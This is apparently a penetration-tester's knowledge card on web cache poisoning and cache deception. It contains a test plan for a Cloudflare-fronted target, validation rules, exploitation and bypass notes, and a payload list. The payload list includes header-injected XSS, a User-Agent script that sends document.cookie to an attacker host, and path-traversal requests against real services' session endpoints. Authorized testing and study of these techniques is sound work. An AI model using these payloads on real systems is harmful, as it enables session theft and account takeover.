# Cache Poisoning and Cache Deception

`pentesting-web/cache-deception/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/cache-deception/README.md)

> Manipulating shared caches to either serve attacker-controlled content to all users (poisoning) or capture another user's sensitive response (deception), via unkeyed inputs, URL/normalization discrepancies, extension confusion, and CSPT chains.

## Fire when you see (fingerprints)
- Cache status headers: X-Cache: miss/hit, CF-Cache-Status, Age, Cache-Control (public/max-age vs private/no-store), Vary
- Response reflects request headers: X-Forwarded-Host, X-Forwarded-For, X-Forwarded-Scheme, X-Host in body/redirects/OG tags/script src
- Static-extension caching: .css/.js/.png/.avif paths cached regardless of content-type
- Authenticated HTML page returning X-Cache: MISS then HIT on replay; per-user secrets (JWT/CSRF/email) embedded in HTML/inline JS
- SPA concatenating user-controlled path segment into API URL while attaching auth header (CSPT)
- CDN that caches path /share/* without normalizing %2F..%2F


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm the CF edge + a response that is BOTH personalized and cacheable — point at the live markers (`server: cloudflare`, `cf-cache-status`, `cf-ray`, `__cf_bm`, and the per-user `x-user-id` / `ig-usid` CSRF token embedded in authed HTML) · *expect:* an authed page carrying secrets whose disposition is not hard `no-store` · *→* pass: P1 · fail: every authed HTML is `cache-control: no-store`+`cf-cache-status: DYNAMIC` (as the www baseline shows) → deception half absent, run the poisoning track (P2.3) only.
- [P0.1b] *Regression gate:* engagement memory records **WCD remediated estate-wide 2026-07-14** (known-exhausted). Treat the deception half as a regression re-test of that fix; the poisoning half (header reflection into a cached object) is NOT covered by a deception fix and stays live. If every deception probe returns DYNAMIC/404 → remediation holds, write-back blocked-by-control.
- [P0.2] establish controlled attacker+victim sessions; proxy on; capture a clean baseline of one authed secret-bearing request and one static asset. Note: **CF strips the query string on www** → isolate a poisoned/primed key with a distinct locale path (`/en/` vs `/de/`), never `?cb=`.

**P1 · Surface mapping**
- [P1.1] authed HTML embedding per-user secrets (ig-usid CSRF token read from a GET, `x-user-id`, account email) — deception sinks.
- [P1.2] static-extension assets on the CF default cacheable list (`/assets/*.js|.css`, `<cdn-host>`) — poisoning sinks and extension-confusion deception targets.
- [P1.3] endpoints reflecting request headers (X-Forwarded-Host/Scheme, Host port) into body/redirect/OG tags, and Vue code concatenating a user-controlled path segment into a `process=`/clutch API URL while attaching session (CSPT-WCD) — dynamic-into-key sinks.

**P2 · Detection probes**
- [P2.1] *trigger:* authed secret page · *do:* extension-confusion suffixes from Detection (`/nonexistent.css`, `/.js`, `/%2e%2e/test.js`) · *expect:* 200 with the authed HTML body served/keyed as static, `cf-cache-status` MISS→HIT on replay · *→* pass: P3.1 · fail: P2.2.
- [P2.2] *do:* authenticate, replay the exact request in Repeater; also compare with vs without `Accept-Encoding: gzip` (compression-mismatch private-marker drop) · *expect:* `cf-cache-status` MISS→HIT, `Age` climbs, body still carries secrets · *→* fail (DYNAMIC/no-store holds): remediation stands, note and go P2.3.
- [P2.3] *trigger:* cacheable asset · *do:* single curated header probe (X-Forwarded-Host canary) — manual, NOT a Param Miner spray · *expect:* canary reflected into script `src`/redirect/OG tag of the response · *→* pass: P3.2. Floor: no-automated-abuse — hand-send a short header list, not a scanner.
- [P2.4] *do:* inject `../` into the user-controlled API path segment (CSPT) · *expect:* authed fetch retargets to a cacheable `.css` variant of a token endpoint (`?userId=../../../v1/token.css`, see Payloads).

**P3 · Confirmation**
- [P3.1] *do (deception):* from a second, independent client (attacker session/unauth) GET the exact victim-primed URL · *expect:* victim's secret-bearing body returned to the attacker = cross-identity retrieval. Floor: stop at ONE redacted secret (third-party-PII floor).
- [P3.2] *do (poisoning):* baseline asset vs one-changed-header, then re-request clean · *expect:* the poisoned object served from cache (`cf-cache-status: HIT`) to a second client. Floor: poison ONLY a key you own (distinct locale path / attacker-primed) — never a shared prod key real users hit.

**P4 · Exploitation ladder**
- [P4.1] *read:* retrieve one victim secret (ig-usid CSRF / x-user-id / email) via the cached key — stop at one record.
- [P4.2] *write/script-control:* if header-reflection lands in script `src`, cache a JS 301→attacker JS (stored-XSS seed), or via CSPT retrieve one victim token JSON under a public key — demonstrate on your own keyed variant only, one token redacted.

**P5 · Escalation & chaining**
- [P5.1] cross-user stored XSS → zero-click ATO by exfil of `document.cookie` — but first confirm `HttpOnly` on the session cookie (likely set here); if set, cookie-theft is blunted → pivot to reading ig-usid/account secrets from the rendered DOM. SameSite=Lax → seed the authed cache via top-level nav (meta refresh), not a subresource.
- [P5.2] chain to sibling classes (Related): cache-poisoning-via-url-discrepancies.md (delimiter keying of a dynamic page), cache-poisoning-to-dos.md (blank asset), http-request-smuggling as a poison/deceive delivery vector. Sitecore chain N/A (PHP/nginx/Vue stack).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + deceived/poisoned response + the one changed variable + before/after cache headers (`cf-cache-status` MISS→HIT, `Age`) + raw req/resp + screenshot/HAR, with the single secret redacted; prove a SECOND independent client receives the cached object. Run the 8-gate. Severity = demonstrated ceiling: secret-harvest → ATO only if ATO is actually shown; a self-only cached entry = info. If the regression gate holds, severity = none — log the regression.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory. A refutation ("WCD still remediated, verified <date>") is first-class — it spares the next session re-firing dead ground.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a SECOND, independent client (fresh connection / clean cache, no victim session) retrieves the cached object and observes — for deception: the victim's secret-bearing body served from cache under a key the attacker can request; for poisoning: the attacker-controlled response (a benign DOM marker executes, or `Location`/script `src` carries the attacker value to an external origin) served from cache. Confirm `cf-cache-status` MISS→HIT + `Age>0` on the exact key, ALWAYS against a fresh-connection/clean-cache CONTROL — ordinary reuse causes false positives.
- **Success shapes:** extension-confusion deception (`profile.php/x.css`, `/.js`, `/%2e%2e/test.js`, `.avif` → HTML+secret cached under a static key); authed-HTML WCD (`X-Cache`/`cf-cache-status` MISS→HIT on replay, secret in body, `?cacheBuster=` isolates the key); compression-mismatch (`private` dropped only with `Accept-Encoding: gzip`); CSPT-WCD (`../` retargets the authed fetch to `/v1/token.css` cached publicly); poisoning via an unkeyed header reflected into script `src`/redirect/OG tag (`X-Forwarded-Host`/`-Scheme`/`-For`, `Host` casing/port); cookie reflection; fat GET; parameter cloaking (`;`); path traversal (`%2F..%2F`) to a sensitive endpoint; HRS-delivered poison/deceive. Per-CDN: CF default-extension list, `Vary`-keyed `User-Agent`. A miss in one shape is not a negative for the others.
- **Benign proof (floor):** poison/prime ONLY a key you own (distinct locale path / attacker `?cacheBuster=`), never a shared prod key real users hit; for deception, retrieve exactly ONE redacted secret from your own controlled victim and STOP; let the key's TTL expire; XSS proof = benign DOM marker, not `alert()`.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: cross-user stored XSS under a static/HTML key → zero-click ATO (Critical, only if ATO is actually shown and cookies are non-`HttpOnly` / DOM secrets readable); cache-deception harvest of session/CSRF/token material → targeted ATO (Critical when shown, else High cross-identity read); self-only cached entry = Info. If the 2026-07-14 estate-wide WCD remediation holds → `unreached`/blocked-by-control.
- **Fallback:** clean deterministic oracle (second-client cache retrieval + MISS→HIT on a clean-cache control); where the cached secret is access-controlled data, ground the cross-identity judgment in the per-role access map (`COVERAGE-MODEL.md`).

**Dedup:** mixed · key = deception/info-disclosure collapses by root cause (the cache-key misconfiguration that stores a personalized/secret response under a sharable key → one finding + count of affected routes); poisoning stays per-input (each unkeyed input × cacheable route-template that stores a malicious response = its own fix) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Discover unkeyed inputs with Param Miner (brute-force params/headers that change response but are not in cache key)
- Send bad/illegal header -> 400, then normal request; if 400 served from cache it is cacheable error (DoS/poison signal)
- Inspect X-Cache/Age/Cache-Control/Vary; test with different browsers and User-Agents
- Cache deception: request profile.php/nonexistent.js, /.js, /.css, /test.js, /../test.js, /%2e%2e/test.js, lesser-known .avif; check sensitive body returned + cached
- Authenticated HTML WCD: authenticate, replay exact request in Repeater, compare X-Cache/Age/Cache-Control, inspect cached body for secrets; add attacker ?cacheBuster=1 to isolate key
- Compression mismatch: compare authenticated endpoint cache headers with and without Accept-Encoding: gzip (RubyGems Rack::Deflater before Rack::ETag losing private)
- CSPT WCD: find client code concatenating user input into API path + auth header; inject ../ to retarget to cacheable .css variant


## Exploitation
- Classic poisoning: reflect X-Forwarded-Host/X-Forwarded-For unsanitized into script src or redirect, get cached, served to all
- JS asset redirect->stored XSS: X-Forwarded-Host makes /assets/main.js a 301 to attacker JS across subdomains
- Open Graph meta poisoning via X-Forwarded-Host -> stored XSS distributed by social scrapers
- Method-override DoS: X-HTTP-Method-Override: HEAD on static asset -> cacheable 200 Content-Length:0 empties bundle
- Scheme spoof: X-Forwarded-Scheme: http on static asset -> cacheable 301 redirect loop (DoS)
- Fat GET: param in URL (keyed) and body (used by backend) diverge
- Parameter cloaking: ; separator (Ruby) hides unkeyed params inside keyed ones
- Path-traversal cache poisoning: /share/%2F..%2Fapi/auth/session?cachebuster=123 caches sensitive endpoint (ChatGPT ATO)
- Cookie-reflection: Cookie value reflected unsanitized -> XSS cached for bucket (Discourse type-cast color_scheme_id)
- Header-reflection XSS + CDN/WAF .js seeding race (parallel .js + / request) -> poisoned HTML variant
- Sitecore pre-auth HtmlCache write via XAML AddToCache reflective call
- Cache deception: profile.php/x.css returns HTML with secrets, cached under .css key, attacker fetches it
- CSPT+extension caching: traversal redirects authenticated fetch to /v1/token.css, CDN caches victim token JSON under public key


## Escalation
- Cross-user stored XSS -> zero-click ATO by mass-exfiltrating document.cookie when cookies not HttpOnly
- Cache deception of authenticated HTML -> harvest JWT/CSRF/session material -> targeted ATO
- Path-traversal poisoning -> steal auth token / OpenAI API key from /api/auth/session
- CSPT WCD -> public retrieval of victim token JSON = full ATO
- Sitecore HtmlCache poisoning -> chain post-auth deserialization RCE
- PURGE verb exposed -> on-demand re-poison / flush healthy entry


## Bypasses
- Cache key uses Host only while origin templates X-Forwarded-Host -> single response poisons all
- CDN normalizes Host casing for key but forwards raw casing to origin
- CDN does not decode/normalize %2F..%2F but origin does
- siz%65 URL-encoded duplicate param omitted by cache but used by backend (Fastly/Varnish)
- Illegal header field (\) forwarded and cached as 400 when Cache-Control absent (Akamai)
- ATS CVE-2021-27577: fragment forwarded to backend but excluded from cache key (/#/../?r=javascript:alert(1))
- Cloudflare previously cached 403 (S3/Azure bad-Authorization) responses
- Extension-based caching treats .css/.js suffix as static, ignores sensitive Vary headers
- gzip response skips Rack::ETag private marking -> shared cacheable key-bearing response
- SameSite=Lax: use top-level navigation (meta refresh/link) not subresource to send victim cookie


## Payloads
```
GET / \n Host: target \n X-Forwarded-Host: evil.com
GET /assets/main.js \n X-Forwarded-Host: attacker.com
curl -H 'Content-Type: invalid-value' https://github.com/user/repo ; curl -X PURGE https://github.com/user/repo
GET /static/app.js \n X-HTTP-Method-Override: HEAD
GET /static/logo.png \n X-Forwarded-Scheme: http
X-Forwarded-Host: a."?><script>alert(1)</script>
Host: TaRgEt.CoM (casing mismatch)
https://chat.openai.com/share/%2F..%2Fapi/auth/session?cachebuster=123
Cookie: fehost=asd"%2balert(1)%2b" ; color_scheme_id=2"><b data-cache-probe=1>
GET /contact/report-abuse?report=albinowax (body: report=innocent-victim) [fat GET]
User-Agent: Mo00ozilla/5.0</script><script>new Image().src='https://attacker.oastify.com?a='+document.cookie</script>
POST /-/xaml/Sitecore.Shell.Xaml.WebControl __PARAMETERS=AddToCache("key","<html>payload</html>")&__SOURCE=...&__ISEVENT=1
profile.php/nonexistent.js , profile.php/%2e%2e/test.js
?userId=../../../v1/token.css -> https://api.example.com/v1/token.css
GET /?cacheBuster=1 with victim session cookie
<meta http-equiv=refresh content="0; url=https://target.com/?cacheBuster=1"> (SameSite=Lax top-level nav to seed authed cache)
```


## Tools
- Param Miner (Burp)
- Web Cache Vulnerability Scanner (wcvs -u example.com)
- toxicache (Go scanner)
- CacheDecepHound (Python)
- Burp Repeater 'Send group in parallel' single-packet; Burp Proxy Match & Replace
- iustin24 new-headers gist


## Notes
- Poisoning = malicious content served to others; Deception = victim's sensitive content stored and retrieved by attacker
- Cache deception needs proxy caching by extension not content-type (profile.php/x.css has text/html mime but cached)
- Vary header can turn unkeyed header into keyed (must know victim's User-Agent to target)
- A bare Cache-Control: no-cache is NOT equivalent to private; verify at CDN
- RubyGems issue fixed Jul 2026, model not current exploit; Sitecore chain detailed in sitecore README


## Related
- pentesting-web/cache-deception/cache-poisoning-to-dos.md
- pentesting-web/cache-deception/cache-poisoning-via-url-discrepancies.md
- pentesting-web/http-request-smuggling/index.html
- pentesting-web/special-http-headers.md
- pentesting-web/content-security-policy-csp-bypass/ (trusted-loader selector hijacking)
- network-services-pentesting/pentesting-web/sitecore/README.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Multi-hit cache-commit persistence loops (Shopify case): some multi-layer caches require several identical hits before committing a poisoned object, and a single shared cache can span many localized hosts for cross-domain blast radius. Card mentions the parallel .js race but not the 'reseed N times in a loop then verify' primitive. Add a one-liner: repeat identical poison GETs until HIT, then crawl sibling hosts sharing the namespace.
- HTTP Request Smuggling -> cache poisoning/deception: raw explicitly points to using request smuggling to poison/deceive caches. Card only lists http-request-smuggling under Related with no note that smuggling is itself a cache-poison/deception delivery vector. Add to Exploitation/Escalation.

**Accuracy / corrections:**
- Card's 'Easiest' payload line labels X-Forwarded-For reflection but uses an X-Forwarded-Host script payload; raw has the same mild mismatch, so not card-introduced, but the card perpetuates conflating XFF-reflection with the XFH payload.
